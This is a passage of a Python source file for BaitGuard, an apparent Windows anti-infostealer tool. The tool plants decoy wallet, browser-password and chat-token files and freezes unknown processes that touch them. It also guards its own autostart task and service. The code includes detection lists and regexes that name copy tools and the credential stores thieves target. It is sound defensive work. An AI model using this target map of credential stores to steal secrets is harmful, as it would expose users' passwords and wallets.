        return "Rechte/Besitzer geaendert"
    if mask & (WRITE_DATA | APPEND_DATA) and not mask & READ_DATA:
        return "veraendert/ueberschrieben"
    return "gelesen"


ACCESS_TEXT = {  # readable sentence per access type: (blocked, got through)
    "gelesen": ("wollte die Datei lesen – Windows hat es blockiert, nichts gestohlen", "hat die Datei gelesen"),
    "veraendert/ueberschrieben": ("wollte die Datei ändern – Windows hat es blockiert, die Datei ist unverändert",
                                  "hat die Datei geändert"),
    "verschoben/umbenannt/geloescht": ("wollte die Datei umbenennen, verschieben oder löschen – Windows hat es "
                                       "blockiert, die Datei ist unverändert", "hat die Datei umbenannt, verschoben oder gelöscht"),
    "Rechte/Besitzer geaendert": ("wollte die Zugriffsrechte der Datei ändern – Windows hat es blockiert",
                                  "hat die Zugriffsrechte der Datei geändert"),
}


def access_text(mask, failed):
    return ACCESS_TEXT[describe_mask(mask)][0 if failed else 1]


def in_system_dir(path):
    """Does the program live directly in a folder that only admins may write to?
    (Subfolders like C:\\Windows\\Temp or System32\\Tasks are writable by everyone.)"""
    p = (path or "").lower()
    return os.path.dirname(p) in SYSTEM_DIRS or p.startswith(DEFENDER_DIRS)


class _GUID(ctypes.Structure):
    _fields_ = [("d1", ctypes.c_uint32), ("d2", ctypes.c_uint16), ("d3", ctypes.c_uint16),
                ("d4", ctypes.c_ubyte * 8)]


class _WTFileInfo(ctypes.Structure):
    _fields_ = [("cbStruct", ctypes.c_uint32), ("path", ctypes.c_wchar_p), ("hFile", ctypes.c_void_p),
                ("known", ctypes.c_void_p)]


class _WTData(ctypes.Structure):
    _fields_ = [("cbStruct", ctypes.c_uint32), ("policy", ctypes.c_void_p), ("sip", ctypes.c_void_p),
                ("ui", ctypes.c_uint32), ("revocation", ctypes.c_uint32), ("union", ctypes.c_uint32),
                ("file", ctypes.POINTER(_WTFileInfo)), ("state_action", ctypes.c_uint32),
                ("state", ctypes.c_void_p), ("url", ctypes.c_wchar_p), ("prov_flags", ctypes.c_uint32),
                ("ui_context", ctypes.c_uint32), ("sig_settings", ctypes.c_void_p)]


_SIGNED = {}


def is_signed(path):
    """Valid embedded Authenticode signature (WinVerifyTrust, offline, milliseconds)?
    shortcut: catalog-signed Windows files count as unsigned; they do not touch baits."""
    if not path or not os.path.isfile(path):
        return False
    key = (path.lower(), os.path.getmtime(path), os.path.getsize(path))  # replaced (even with faked timestamp) -> check again
    if key not in _SIGNED:
        action = _GUID(0x00AAC56B, 0xCD44, 0x11D0, (ctypes.c_ubyte * 8)(0x8C, 0xC2, 0x00, 0xC0, 0x4F, 0xC2, 0x95, 0xEE))
        fi = _WTFileInfo(ctypes.sizeof(_WTFileInfo), path, None, None)
        data = _WTData(cbStruct=ctypes.sizeof(_WTData), ui=2, union=1, file=ctypes.pointer(fi), state_action=1,
                       prov_flags=0x1000)  # 2 = no UI, 1 = file, 1 = verify, 0x1000 = no internet
        wvt = ctypes.windll.wintrust.WinVerifyTrust
        wvt.argtypes = [ctypes.c_void_p, ctypes.POINTER(_GUID), ctypes.POINTER(_WTData)]
        wvt.restype = ctypes.c_long
        ok = wvt(None, ctypes.byref(action), ctypes.byref(data)) == 0
        data.state_action = 2  # release verify data
        wvt(None, ctypes.byref(action), ctypes.byref(data))
        _SIGNED[key] = ok
    return _SIGNED[key]


_ORIG = {}


def original_name(path):
    """OriginalFilename from the version info, lowercase ('' if none): a renamed python.exe stays python."""
    try:
        key = (path.lower(), os.path.getmtime(path))
    except (OSError, AttributeError):
        return ""
    if key not in _ORIG:
        name = ""
        try:
            import win32api
            lang, cp = win32api.GetFileVersionInfo(path, "\\VarFileInfo\\Translation")[0]
            name = win32api.GetFileVersionInfo(path, f"\\StringFileInfo\\{lang:04x}{cp:04x}\\OriginalFilename") or ""
        except Exception:
            pass
        if len(_ORIG) > 500:
            _ORIG.clear()
        _ORIG[key] = name.strip().lower()
    return _ORIG[key]


def script_host(path):
    return os.path.basename((path or "").lower()) in SCRIPT_HOSTS or original_name(path) in SCRIPT_HOSTS


WINDOWSAPPS = "c:\\program files\\windowsapps\\"


def package_dir(path):
    """Folder of a Store/MSIX app (C:\\Program Files\\WindowsApps\\<package>), '' otherwise.
    Only Windows writes there, and only files of a signed package."""
    p = (path or "").lower()
    return WINDOWSAPPS + p[len(WINDOWSAPPS):].split("\\", 1)[0] if p.startswith(WINDOWSAPPS) and "\\" in p[len(WINDOWSAPPS):] else ""


def app_name(path, with_file=True):
    """Name a person knows ('OpenAI Codex', 'Riot Client') instead of a file name.
    Store apps: from the protected package folder. Others: from the version info - the file writes that itself,
    so the file name stays in brackets."""
    pkg = package_dir(path)
    if pkg:
        parts = os.path.basename(path[:len(pkg)]).split("_")[0].split(".")
        if len(parts) > 1 and re.fullmatch(r"[0-9A-Fa-f]{8}", parts[0]):  # publisher id (B9ECED6F.ArmouryCrate)
            parts = parts[1:]
        return " ".join(parts)
    exe = os.path.basename(path or "")
    try:
        import win32api
        lang, cp = win32api.GetFileVersionInfo(path, "\\VarFileInfo\\Translation")[0]
        for key in ("FileDescription", "ProductName"):  # ProductName of Windows files: "Microsoft Windows Operating System"
            v = (win32api.GetFileVersionInfo(path, f"\\StringFileInfo\\{lang:04x}{cp:04x}\\{key}") or "").strip()
            if v:
                return v if not with_file or v.lower() in (exe.lower(), os.path.splitext(exe)[0].lower()) else f"{v[:60]} ({exe})"
    except Exception:
        pass
    return exe if with_file else os.path.splitext(exe)[0]


def process_origin(pid):
    """Command line, the programs above it (parent first, at most 4) and the working folder."""
    import psutil
    try:
        proc = psutil.Process(pid)
        cmd, chain = proc.cmdline(), []
        try:  # NODE_OPTIONS can preload code without showing it in the command line: check it like arguments
            cmd += proc.environ().get("NODE_OPTIONS", "").split()
        except Exception:
            cmd.append("--eval")  # environment unreadable: fail safe, own_app_helper says no
        try:
            cwd = proc.cwd()
        except Exception:
            cwd = ""
        for a in proc.parents()[:4]:
            try:
                chain.append(a.exe())
            except Exception:
                chain.append("")
        return cmd, chain, cwd
    except Exception:
        return [], [], ""


def scripted(chain, own_pid=0):
    """Started by a script or an unknown program? Then an unsigned helper in Program Files (Git's cat/cp/env)
    is only its tool and must not read password stores on its own permit (G49-1)."""
    # shortcut: a parent that already exited is not seen (Python 3 helper started then quit), upgrade with ETW start events
    for c in chain:
        low = (c or "").lower()
        if c is None:
            return True  # starter unknown (helper already gone): suspicious
        if not c:
            continue  # unreadable = elevated/protected parent (services), not a user-level thief
        if script_host(c) or os.path.basename(low) == "wmiprvse.exe" \
                or not (low.startswith(ADMIN_PREFIXES) or in_system_dir(low)) and classify(c, -1, own_pid) == "freeze":
            # WMI: a remote/scripted start that hides the real starter (G54-1, Git cp copied the Edge store)
            return True
    return False


CODE_OPTIONS = {"-e", "--eval", "-p", "--print", "-r", "--require", "--import", "-c", "--loader",
                "--experimental-loader", "--env-file", "--experimental-policy", "--snapshot-blob"}


def own_app_helper(exe, cmd, chain, cwd=""):
    """Script host (node.exe) shipped inside a Store app and started by that same app - e.g. the ChatGPT/Codex
    browser extension. A thief who borrows that node.exe starts it himself (other starter) or hands it his own
    script (path outside the package, -e code): both stay frozen.
    shortcut: a forged parent PID plus code via stdin could still pass; needs a targeted attack on this one app."""
    pkg = package_dir(exe)
    if not pkg or not script_host(exe):
        return False
    for a in cmd[1:]:
        low = a.lower()
        # options that run foreign code (inline, preload, loader) or open a debugger port; "--x v" and "--x=v" alike (A46-1)
        if low.split("=", 1)[0] in CODE_OPTIONS or low.startswith(("--inspect", "--debug", "--env-file")):
            return False
        # any other "--x=value" that loads a file or URL must point into the package too (A47-1: no endless name list)
        value = low.split("=", 1)[1] if low.startswith("-") and "=" in low else ""
        if value.startswith(("data:", "http:", "https:")):
            return False
        if value.startswith("file:") or "\\" in value or "/" in value:  # any path, also "sub\\..\\..\\x" (V48-1)
            full = os.path.normpath(os.path.join(cwd or "C:\\", re.sub(r"^file:/*", "", value))).lower()
            if not full.startswith(pkg + "\\"):
                return False
        if not a.startswith("-"):  # the script: relative to the folder the program runs in
            full = os.path.normpath(os.path.join(cwd or "C:\\", a)).lower()
            if not full.startswith(pkg + "\\"):
                return False
    return any(package_dir(c) == pkg and not script_host(c) for c in chain)


def renamed_known(path):
    """A browser or other store owner under another name (msedge.exe as svc.exe): borrows the vendor's
    signature. Only known names count - many apps have their own internal name (Roblox: robloxapp.exe)."""
    orig = original_name(path)
    # helpers next to the real program (Discord's updater_launcher.exe is "discord.exe" inside) stay trusted
    return (orig != os.path.basename((path or "").lower()) and any(orig in o for o in STORE_OWNERS.values())
            and not os.path.isfile(os.path.join(os.path.dirname(path), orig)))


def same_program(pid, exe):
    """Does pid still belong to exe? (PIDs get reused within seconds)"""
    import psutil
    if not exe or not os.path.isabs(exe):
        return True  # nothing to compare with
    try:
        return os.path.normcase(psutil.Process(pid).exe()) == os.path.normcase(exe)
    except psutil.NoSuchProcess:
        return False
    except psutil.Error:
        return True  # no right to read the path: keep the old behaviour


def starter_alive(pid, exe, child_start):
    """Is pid still the program exe that started a child at child_start? A PID taken over later by another
    process (even of the same program) is younger than the child: never freeze that one (G50-1, G51-1)."""
    import psutil
    if not exe or not same_program(pid, exe):
        return False
    try:
        return psutil.Process(pid).create_time() <= child_start + 1  # +1 s: clocks of Sysmon and Windows differ
    except psutil.NoSuchProcess:
        return False
    except psutil.Error:
        return True  # no right to read it: same_program already matched the path


def starter_exe(pid, child_start):
    """Path of the still running parent pid, if it is older than the child; "" otherwise."""
    import psutil
    try:
        p = psutil.Process(pid)
        return p.exe() if p.create_time() <= child_start + 1 else ""
    except psutil.Error:
        return ""


def classify(process_path, pid, own_pid):
    """'ignore' | 'alert' | 'signed' | 'freeze'"""
    p = (process_path or "").lower()
    name = os.path.basename(p)
    if pid == 0 or pid == own_pid or p == OWN_EXE:  # also earlier BaitGuard instances
        return "ignore"
    if pid == 4:  # kernel, e.g. access via a network share: cannot be frozen
        return "alert"
    if name in TRUSTED_NAMES and in_system_dir(p):
        return "ignore"
    if name in NEVER_FREEZE and os.path.dirname(p) in SYSTEM_DIRS:
        return "alert"
    host = script_host(process_path)  # also a signed python.exe renamed to chrome.exe
    if os.path.dirname(p) in SYSTEM_DIRS and not host:
        return "alert"  # dllhost, prevhost, WmiPrvSE ...: freezing would hang Explorer/WMI
    if not host and not renamed_known(process_path) and is_signed(process_path):
        return "signed"  # verified app (Roblox, Discord, Steam ...): only warn
    return "freeze"


def bait_specs(appdata, localappdata, desktop, documents=None):
    """(file path, root folder created only by us or None, content in bytes)"""
    rnd = os.urandom
    specs = [
        (os.path.join(appdata, "Electrum", "wallets", "default_wallet"), os.path.join(appdata, "Electrum"),
         json.dumps({"wallet_type": "standard", "seed_version": 52, "use_encryption": True,
                     "keystore": {"type": "bip32", "xpub": "zpub6r" + rnd(40).hex()}}).encode()),
        (os.path.join(appdata, "Exodus", "exodus.wallet", "seed.seco"), os.path.join(appdata, "Exodus"),
         b"SECO" + rnd(1020)),
        (os.path.join(appdata, "Bitcoin", "wallet.dat"), os.path.join(appdata, "Bitcoin"),
         b"\x00\x00\x00\x00\x01\x00\x00\x00" + rnd(4088)),
        (os.path.join(localappdata, "Chromium", "User Data", "Default", "Login Data"),
         os.path.join(localappdata, "Chromium"), b"SQLite format 3\x00" + rnd(8176)),
        # more typical infostealer targets (each only if the real program is not installed)
        (os.path.join(localappdata, "BraveSoftware", "Brave-Browser", "User Data", "Default", "Login Data"),
         os.path.join(localappdata, "BraveSoftware"), b"SQLite format 3\x00" + rnd(8176)),
        (os.path.join(appdata, "Opera Software", "Opera Stable", "Login Data"),
         os.path.join(appdata, "Opera Software"), b"SQLite format 3\x00" + rnd(8176)),
        (os.path.join(localappdata, "Yandex", "YandexBrowser", "User Data", "Default", "Ya Passman Data"),
         os.path.join(localappdata, "Yandex"), b"SQLite format 3\x00" + rnd(8176)),
        (os.path.join(appdata, "discord", "Local Storage", "leveldb", "000005.ldb"),
         os.path.join(appdata, "discord"), b"_https://discord.com\x00\x01token\"" + rnd(24).hex().encode() + b"\""),
        (os.path.join(appdata, "Telegram Desktop", "tdata", "key_datas"),
         os.path.join(appdata, "Telegram Desktop"), b"TDF$" + rnd(508)),
        (os.path.join(appdata, "atomic", "Local Storage", "leveldb", "000003.log"),
         os.path.join(appdata, "atomic"), rnd(2048)),
        (os.path.join(appdata, "Ethereum", "keystore", "UTC--2024-03-11T09-14-55.123Z--8f3a91c2d7e04b5a6c1e9d02f4b7a83c55e1d9a0"),
         os.path.join(appdata, "Ethereum"),
         json.dumps({"version": 3, "crypto": {"cipher": "aes-128-ctr", "ciphertext": rnd(32).hex()}}).encode()),
        (os.path.join(appdata, "FileZilla", "sitemanager.xml"), os.path.join(appdata, "FileZilla"),
         b'<?xml version="1.0"?><FileZilla3><Servers><Server><Host>ftp.mustermann-webspace.de</Host>'
         b'<User>admin</User><Pass encoding="base64">U29tbWVyMjAyNCE=</Pass></Server></Servers></FileZilla3>'),
    ]
    # OneDrive would sync (= read) the file and get frozen doing so.
    if desktop and "onedrive" not in desktop.lower():
        specs[:0] = [(os.path.join(desktop, BAIT_KINDS[k][0]), None, BAIT_KINDS[k][1]())
                     for k in ("passwords", "codes", "seed")]
    # Ransomware baits: "!" sorts before all letters -> an encryptor usually hits them first.
    # No images/PDFs: Explorer reads their content for thumbnails and would trigger an alarm.
    if documents and "onedrive" not in documents.lower():
        specs += [(os.path.join(documents, BAIT_KINDS[k][0]), None, BAIT_KINDS[k][1]()) for k in ("bank", "keepass")]
    return specs


COPY_TOOLS = {"esentutl.exe", "robocopy.exe", "certutil.exe", "xcopy.exe", "findstr.exe", "expand.exe", "forfiles.exe",
              # Git/MSYS and other Unix tools in Program Files: copy or dump a file named on the command line (G54-1)
              "cp.exe", "cat.exe", "dd.exe", "tar.exe", "head.exe", "tail.exe", "base64.exe", "xxd.exe", "od.exe",
              "split.exe", "gzip.exe", "zip.exe", "7z.exe", "7za.exe", "rsync.exe", "scp.exe", "install.exe"}
STORE_CMD_RE = re.compile(r"user data|login data|\bcookies\b|local state|web data|local storage|leveldb|\btdata\b"
                          r"|logins\.json|key4\.db|robloxcookies|config\.vdf|loginusers\.vdf|ssfn|launcher_accounts"
                          r"|launcher_msa", re.I)
CMD_PATH_RE = re.compile(r'[A-Za-z]:\\[^"<>|*?\r\n]*')


def long_paths(cmdline):
    """8.3 short names (USERDA~1, LOGINS~1.JSO, hash forms like USXK3F~1) in a command line -> long names.
    Segment by segment via GetLongPathNameW: a segment may carry the following arguments ("LOGIND~1 /d out")."""
    if "~" not in cmdline:
        return cmdline
    buf = ctypes.create_unicode_buffer(32768)

    def fix(m):
        out = []
        for seg in m.group(0).split("\\"):
            if "~" in seg and out:
                words = seg.split(" ")
                for n in range(len(words), 0, -1):  # longest part that exists (names may contain spaces)
                    head = " ".join(words[:n])
                    if ctypes.windll.kernel32.GetLongPathNameW("\\".join(out + [head]), buf, len(buf)):
                        seg = buf.value.rsplit("\\", 1)[-1] + seg[len(head):]
                        break
            out.append(seg)
        return "\\".join(out)
    return CMD_PATH_RE.sub(fix, cmdline)


def copy_store_match(image, cmdline):
    """Copy tool whose command line names a password/cookie store? It copies in 0.2 s, faster than the
    read event arrives: stop it at process start, whoever started it (also WMI or an ended parent)."""
    return ((os.path.basename(image or "").lower() in COPY_TOOLS or original_name(image) in COPY_TOOLS)
            and STORE_CMD_RE.search(long_paths(cmdline or "")) is not None)


def shell_redirect(image):
    """Shells whose command line can redirect a file into a copy (G58-4)."""
    return os.path.basename((image or "").lower()) in ("cmd.exe", "bash.exe", "sh.exe", "powershell.exe", "pwsh.exe")


def cmd_args(cmdline):
    """Split a command line exactly like Windows does for the started program (quotes, backslashes)."""
    shell32 = ctypes.WinDLL("shell32")
    shell32.CommandLineToArgvW.restype = ctypes.POINTER(ctypes.c_wchar_p)
    shell32.CommandLineToArgvW.argtypes = [ctypes.c_wchar_p, ctypes.POINTER(ctypes.c_int)]
    n = ctypes.c_int()
    argv = shell32.CommandLineToArgvW(cmdline or "x", ctypes.byref(n))
    if not argv:
        return []
    try:
        return [argv[i] for i in range(n.value)]
    finally:
        ctypes.windll.kernel32.LocalFree(argv)


def arg_path(arg, cwd, home=None, root=None):
    """One argument as a Windows path: MSYS /c/x, /tmp/x, ~/x, /x (Git root) and C:/x forms, relative to the
    program's folder. home = the store owner's profile, root = the Git folder of an MSYS tool (G57-1)."""
    a = arg.strip()
    m = re.match(r"^/([A-Za-z])(/|$)", a)
    if m:
        a = m.group(1).upper() + ":\\" + a[3:]
    elif home and re.match(r"^/tmp(/|$)", a):  # Git for Windows mounts /tmp on the user's TEMP
        a = os.path.join(home, "AppData", "Local", "Temp") + a[4:]
    elif home and re.match(r"^~(/|$)", a):
        a = home + a[1:]
    elif root and a.startswith("/"):
        a = root + a
    a = a.replace("/", "\\")
    if not a or a.startswith("-"):
        return ""
    return os.path.normpath(os.path.join(cwd, a)) if cwd and not os.path.isabs(a) else a


def staged_copies(cmdline, cwd=None):
    """Copies a copy tool already made of a password store named on its command line (G54-1: Git cp started via
    WMI copies 51 KB before its start event arrives, and WmiPrvSE is no starter to stop). Only a file with exactly
    the content (SHA-256) of the named store counts, so no other file named there is ever touched (Q55-1: a
    same-size foreign file on the command line was moved). No age limit: both time stamps can be backdated
    (G64-1, SetFileTime), and an older copy of the passwords is just as stolen. Store unreadable = nothing."""
    # every argument, not a regex over the line: unquoted targets with a following option, relative and MSYS
    # paths were missed (G56-1). Safe to check them all: only a file equal to the store (SHA-256) is moved
    line = long_paths(cmdline or "")
    args = cmd_args(line)
    # option values and dd operands count too: --target-directory=X, of=X (G57-1)
    raw = [v for a in args[1:] for v in ([a] + ([a.split("=", 1)[1]] if "=" in a else []))]
    # a shell line (bash -c '...', cmd /c type ...): quoted parts and redirect targets "> x" (G58-4)
    raw += [m for rx in (r'"([^"]+)"', r"'([^']+)'", r'>>?\s*([^\s"\'<>|&;]+)') for m in re.findall(rx, line)]
    # ... and every bare word: "| tee x", "| python -c ..." (pipe sinks, A59)
    raw += [w.strip("\"'()") for w in re.split(r"[\s|;&<>]+", line) if w.strip("\"'()")]
    prog = (args[0] if args else "").replace("/", "\\").lower()
    root = args[0][:prog.index("\\usr\\bin\\")] if "\\usr\\bin\\" in prog else None
    stores = [p for p in (arg_path(a, cwd, root=root) for a in raw) if p and STORE_CMD_RE.search(p) and os.path.isfile(p)]
    home = next((s[:s.lower().index("\\appdata\\")] for s in stores if "\\appdata\\" in s.lower()), None)
    paths = [p for p in (arg_path(a, cwd, home, root) for a in raw) if p]
    found = []
    for d in paths:
        if d in stores:  # no .exe skip: a target named x.exe was left alone (G57-1); the SHA match guards
            continue
        for src in stores:
            cand = os.path.join(d, os.path.basename(src)) if os.path.isdir(d) else d
            try:
                st = os.stat(cand)
                if (os.path.isfile(cand) and not same_path(cand, src)
                        and st.st_size == os.path.getsize(src) and cand not in found
                        and file_sha256(cand) == file_sha256(src)):
                    found.append(cand)
            except OSError:
                pass
    return found


def clickfix_match(image, parent, cmdline):
    """Script program started by Explorer/Run dialog with a download or obfuscation command?"""
    return (os.path.basename((parent or "").lower()) == "explorer.exe"
            and os.path.basename((image or "").lower()) in CLICKFIX_HOSTS
            and CLICKFIX_RE.search(cmdline or "") is not None)


def ps_stealer_match(text):
    """PowerShell script attacks password/cookie stores AND sends something to the internet?"""
    t = (text or "").lower()
    return any(m in t for m in PS_CRED) and any(m in t for m in PS_EXFIL)


def store_hit(obj, stores):
    """Path from the event -> name of the real password store or None. stores: [(path_lower, name)]"""
    o = (obj or "").lower()
    return next((name for p, name in stores if o == p or o.startswith(p + "\\")), None)


def full_scan_due(last, now, days=30):
    """Last Defender full scan never or more than `days` days ago?"""
    return last is None or now - last > datetime.timedelta(days=days)


def slot_entries(val):
    """Userinit/Shell (comma list) or LSA packages (multi-string) -> single targets; LSA without extension -> .dll."""
    parts = val if isinstance(val, list) else str(val).split(",")
    out = []
    for p in parts:
        p = p.strip().strip('"').strip()
        if p:
            out.append(p + ".dll" if isinstance(val, list) and not os.path.splitext(p)[1] else p)
    return out


def to_open_path(object_name):
    """Path from the event -> openable path (shadow copies come as \\Device\\...)."""
    if object_name.startswith("\\Device\\"):
        return "\\\\?\\GLOBALROOT" + object_name
    return object_name


# ---------------------------------------------------------------- Windows part

def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def load_state():
    try:
        with open(STATE, encoding="utf-8") as f:
            return json.load(f)
    except (OSError, ValueError):
        return []


def save_state(state):
    save_json(STATE, state)


def secure_data_dir():
    """Data folder: only admins/SYSTEM may write, users only read. Take over old data.
    Take ownership first, then reset permissions: this also works if folders or files
    have broken permissions (earlier bug: 'Permission denied' on baits.json)."""
    import win32security, ntsecuritycon as con
    enable_security_privilege()
    os.makedirs(APP_DIR, exist_ok=True)
    _, admins, system = _sids()

    def reset(path, is_dir):
        flags = (con.OBJECT_INHERIT_ACE | con.CONTAINER_INHERIT_ACE) if is_dir else 0
        dacl = win32security.ACL()
        # Users get NO read right: otherwise a thief reads baits.json and avoids the baits on purpose.
        for sid, mask in ((admins, con.FILE_ALL_ACCESS), (system, con.FILE_ALL_ACCESS)):
            dacl.AddAccessAllowedAceEx(win32security.ACL_REVISION_DS, flags, mask, sid)
        # 1. owner (TakeOwnership right is enough), 2. permissions (the owner may always change them)
        win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                           win32security.OWNER_SECURITY_INFORMATION, admins, None, None, None)
        win32security.SetNamedSecurityInfo(path, win32security.SE_FILE_OBJECT,
                                           win32security.DACL_SECURITY_INFORMATION
                                           | win32security.PROTECTED_DACL_SECURITY_INFORMATION,
                                           None, None, dacl, None)

    # If a non-admin created the folder before the first start, they could have poisoned permissions/allowlist/baits.
    # If it is not owned by Administrators, discard the content instead of taking it over.
    try:
        owner = win32security.GetNamedSecurityInfo(
            APP_DIR, win32security.SE_FILE_OBJECT,
            win32security.OWNER_SECURITY_INFORMATION).GetSecurityDescriptorOwner()
    except Exception:
        owner = None
    if owner is not None and owner not in (admins, system):
        log("Datenordner gehoerte nicht Administratoren - Inhalt wird verworfen (moegliche Vorab-Manipulation)")
        for name in os.listdir(APP_DIR):
            q = os.path.join(APP_DIR, name)
            try:
                win32security.SetNamedSecurityInfo(q, win32security.SE_FILE_OBJECT,
                                                   win32security.OWNER_SECURITY_INFORMATION, admins, None, None, None)
                shutil.rmtree(q) if os.path.isdir(q) and not is_reparse(q) else os.remove(q)
            except OSError:
                pass
    reset(APP_DIR, True)
    for name in os.listdir(APP_DIR):
        reset(os.path.join(APP_DIR, name), os.path.isdir(os.path.join(APP_DIR, name)))
    # Old data folder in the user profile: do not take over (everyone writes there), only delete.
    remove_tree(OLD_APP_DIR)
    for old in ("webview", "webview-updater"):  # old window profiles (never worked there, see WEBVIEW_DIR)
        shutil.rmtree(os.path.join(APP_DIR, old), ignore_errors=True)


def install_program():
    """If the .exe does not yet run from Program Files: copy it there (only admins may write there)."""
    if not getattr(sys, "frozen", False):
        return
    src = os.path.dirname(sys.executable)
    if os.path.normcase(src) != os.path.normcase(PROGRAM_DIR):
        shutil.copytree(src, PROGRAM_DIR, dirs_exist_ok=True)


def task_exists():
    return subprocess.run([sysexe("schtasks.exe"), "/query", "/tn", "BaitGuard"], capture_output=True,
                          creationflags=subprocess.CREATE_NO_WINDOW).returncode == 0


TASK_BACKUP = os.path.join(APP_DIR, "task-backup.xml")  # last good task: the watch service restores it
WATCH_FIXED = os.path.join(APP_DIR, "watch_fixed")  # watch service had to repair the task: BaitGuard reports it


def task_raw():
    """Task definition as XML text ('' if missing). XML instead of text: the text depends on the language."""
    r = subprocess.run([sysexe("schtasks.exe"), "/query", "/tn", "BaitGuard", "/xml"], capture_output=True,
                       creationflags=subprocess.CREATE_NO_WINDOW)
    return r.stdout.replace(b"\x00", b"").decode("utf-8", "ignore") if r.returncode == 0 else ""


def task_xml():
    import html
    return html.unescape(task_raw())


def task_ok(raw):
    import html
    return bool(raw) and not task_disabled(raw) and not task_foreign(html.unescape(raw))


def backup_task():
    """Keep a copy of the healthy task (only BaitGuard writes the locked data folder)."""
    raw = task_raw()
    if not task_ok(raw):
        return
    try:
        with open(TASK_BACKUP, encoding="utf-16") as f:
            if f.read() == raw:
                return
    except (OSError, UnicodeError):
        pass
    with open(TASK_BACKUP, "w", encoding="utf-16") as f:  # schtasks /xml wants UTF-16
        f.write(raw)


def scheduler_running():
    import psutil
    try:
        return psutil.win_service_get("Schedule").status() == "running"
    except (psutil.Error, OSError):
        return False


def restore_task():
    """Watch service (SYSTEM): task deleted, switched off or redirected -> put the saved copy back.
    Answer: True if something was repaired."""
    import html
    raw = task_raw()
    if task_ok(raw):
        return False
    if not raw and not scheduler_running():
        return False  # shutdown/boot: Task Scheduler gone, the query failed - the task is not missing
    disabled_only = bool(raw) and not task_foreign(html.unescape(raw))
    try:
        with open(TASK_BACKUP, encoding="utf-16") as f:
            good = not task_foreign(html.unescape(f.read()))  # a planted copy must not start another program
    except (OSError, UnicodeError):
        good = False
    if good:
        subprocess.run([sysexe("schtasks.exe"), "/create", "/tn", "BaitGuard", "/xml", TASK_BACKUP, "/f"],
                       capture_output=True, creationflags=subprocess.CREATE_NO_WINDOW)
    elif disabled_only:  # no copy yet: at least switch it on again (never a redirected task)
        subprocess.run([sysexe("schtasks.exe"), "/change", "/tn", "BaitGuard", "/enable"], capture_output=True,
                       creationflags=subprocess.CREATE_NO_WINDOW)
    else:
        log("Autostart-Aufgabe fehlt oder ist umgelenkt, keine gueltige Sicherung")
        return False
    log("Autostart-Aufgabe war geloescht, aus oder umgelenkt - vom Waechter repariert")  # at once, in events.log
    open(WATCH_FIXED, "w").close()
    return True


def task_disabled(xml):
    """Task switched off (by malware with admin rights)?"""
    return re.search(r"<Settings>.*?<Enabled>false</Enabled>.*?</Settings>", xml, re.S) is not None


def task_runs_only(xml, exe):
    """Exactly one action, it starts exe, no arguments? (A substring test let 'evil.exe <exe>' or a
    second action through.)"""
    cmds = re.findall(r"<Command>\s*\"?([^<\"]*?)\"?\s*</Command>", xml)
    args = re.findall(r"<Arguments>([^<]*)</Arguments>", xml)
    return (len(cmds) == 1 and os.path.normcase(cmds[0].strip()) == os.path.normcase(exe)
            and not any(a.strip() for a in args))


def task_triggers_ok(xml):
    """Logon trigger + 1-minute watchdog trigger, both on and without end, admin rights: as set_autostart makes them."""
    def block(tag):
        m = re.search(rf"<{tag}>(.*?)</{tag}>", xml, re.S)
        return m.group(1) if m else None
    logon, timer = block("LogonTrigger"), block("TimeTrigger")
    for b in (logon, timer):
        if b is None or re.search(r"<Enabled>false</Enabled>|<EndBoundary>|<Duration>", b):
            return False
    return "<Interval>PT1M</Interval>" in timer and "<RunLevel>HighestAvailable</RunLevel>" in xml


def task_foreign(xml):
    """Task starts another program than this BaitGuard, or its triggers/rights were changed (malware with admin rights)?"""
    return getattr(sys, "frozen", False) and bool(xml) and not (task_runs_only(xml, OWN_EXE) and task_triggers_ok(xml))


WATCH_SERVICE = "BaitGuardWatch"  # small SYSTEM service: restarts a killed BaitGuard within ~1 s


def sc(*args, timeout=30):
    return subprocess.run([sysexe("sc.exe")] + list(args), capture_output=True, timeout=timeout,
                          creationflags=subprocess.CREATE_NO_WINDOW).returncode


def watch_service_pid():
    import psutil
    try:
        return psutil.win_service_get(WATCH_SERVICE).pid()
    except (psutil.Error, OSError):
        return None


_CPU_LAST = {}


def cpu_report():
    """Which thread costs CPU, and where: per-thread CPU since the last report plus 100 stack samples (5 s)
    of the busiest one. Testers measured high load; this shows the cause in events.log without py-spy."""
    import collections, psutil, traceback
    try:
        names = {t.native_id: t.name for t in threading.enumerate()}
        now, cur = time.time(), {t.id: t.user_time + t.system_time for t in psutil.Process().threads()}
        last_t = _CPU_LAST.pop("t", None)
        used = {tid: c - _CPU_LAST.get(tid, 0) for tid, c in cur.items()}
        _CPU_LAST.update(cur, t=now)
        if not last_t:
            return  # first round: no base yet
        span = now - last_t
        top = sorted(used.items(), key=lambda x: -x[1])[:4]
        log("CPU (10 min): " + ", ".join(f"{names.get(tid, tid)} {100 * c / span:.1f} %" for tid, c in top))
        ident = top[0][0]  # on Windows the Python thread ident is the OS thread ID (also for event-log callbacks)
        if 100 * top[0][1] / span < 3 or ident not in sys._current_frames():
            return  # idle, or a native thread (WebView2, Windows): nothing to sample
        seen = collections.Counter()
        for _ in range(100):
            f = sys._current_frames().get(ident)
            if f is not None:
                seen[" < ".join(f"{fr.name}:{fr.lineno}" for fr in traceback.extract_stack(f)[::-1][:4])] += 1
            time.sleep(0.05)
        log("CPU-Stichprobe: " + " | ".join(f"{n}x {k}" for k, n in seen.most_common(3)))
    except Exception as e:
        log(f"CPU-Bericht fehlgeschlagen: {e!r}")


def alert_kind(what):
    """Kind of an alarm (picks the advice in the alert window): a real store or ransomware needs other advice."""
    return ("store" if "echte Passwoerter" in what else "copy" if "Kopierprogramm" in what
            else "ransom" if "Ransomware" in what else "tamper" if "BaitGuard zu beenden" in what else "bait")


def watch_fix_text(fixed):
    """Alarm text for an answer of ensure_watch_service()."""
    return {"stopped": "war gestoppt - wieder gestartet",
            "changed": "war deaktiviert oder umgelenkt - repariert",
            "broken": "ist beschaedigt und liess sich nicht neu einrichten - naechster Versuch in 15 Sekunden",
            "nostart": "laesst sich nicht starten - naechster Versuch in 15 Sekunden"}.get(
                fixed, "war geloescht - wieder eingerichtet")


def ensure_watch_service():
    """Install/start the watch service. Answer: None = was fine, else what had to be repaired."""
    import psutil
    if not getattr(sys, "frozen", False):
        return None  # development mode: no service
    import pywintypes
    want = f'"{OWN_EXE}" --watch-service'
    try:
        status = psutil.win_service_get(WATCH_SERVICE).status()
        bad_cfg = watch_service_config_bad(want)
